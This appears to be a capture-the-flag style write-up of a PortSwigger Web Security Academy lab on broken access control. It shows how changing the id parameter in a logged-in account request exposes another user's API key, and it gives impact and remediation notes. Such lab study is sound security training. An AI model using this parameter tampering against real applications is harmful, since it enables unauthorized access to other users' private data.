# \# Lab 4: User ID controlled by request parameter

# 

# \## Category: Broken Access Control

# 

# \## Target

# PortSwigger Web Security Academy

# https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter

# 

# \## Vulnerability

# Horizontal privilege escalation: the application identifies the current

# user via an `id` request parameter on the account page, without verifying

# that the authenticated session actually belongs to that user ID. Any

# logged-in user can view another user's account data simply by changing

# the `id` parameter in the URL.

# 

# \## Steps

# 

# 1\. Logged in with the provided credentials `wiener:peter`.

# 

# 2\. Navigated to the account page:

# &#x20;  `GET /my-account?id=wiener`

# &#x20;  Response showed:

# &#x20;  - Username: wiener

# &#x20;  - API Key: ML8EdACrLEkEEVsVxapmrih7UPEY6Rs4

# 

# 3\. Changed the `id` parameter directly in the URL, with the same

# &#x20;  authenticated session (no re-login):

# &#x20;  `GET /my-account?id=carlos`

# 

# 4\. Response returned `carlos`'s account data instead of an access-denied

# &#x20;  error:

# &#x20;  - Username: carlos

# &#x20;  - API Key: mBj3Cej6xVoM24Qb5rXtjMxC1hZmF9wz

# 

# 5\. Submitted carlos's API key as the solution.

# &#x20;  → Lab status changed to \*\*Solved\*\*.

# 

# \## Impact

# Any authenticated user can read (and in similar labs, modify) another

# user's private data by guessing or enumerating their user identifier.

# This is a classic horizontal privilege escalation / IDOR vulnerability

# that can expose API keys, personal data, or allow account takeover.

# 

# \## Remediation

# \- Never trust a client-supplied identifier to determine which record to

# &#x20; return. Always derive the "current user" from the authenticated

# &#x20; session/token on the server side.

# \- If an identifier must be accepted as a parameter, verify server-side

# &#x20; that it matches the authenticated session's owner (or that the

# &#x20; requester has explicit permission to access that resource).

# \- Avoid exposing sequential or guessable identifiers; prefer non-guessable

# &#x20; (e.g., UUID) identifiers where feasible, as defense in depth — not as

# &#x20; a substitute for proper authorization checks.

# 

# \## Status: Solved ✅

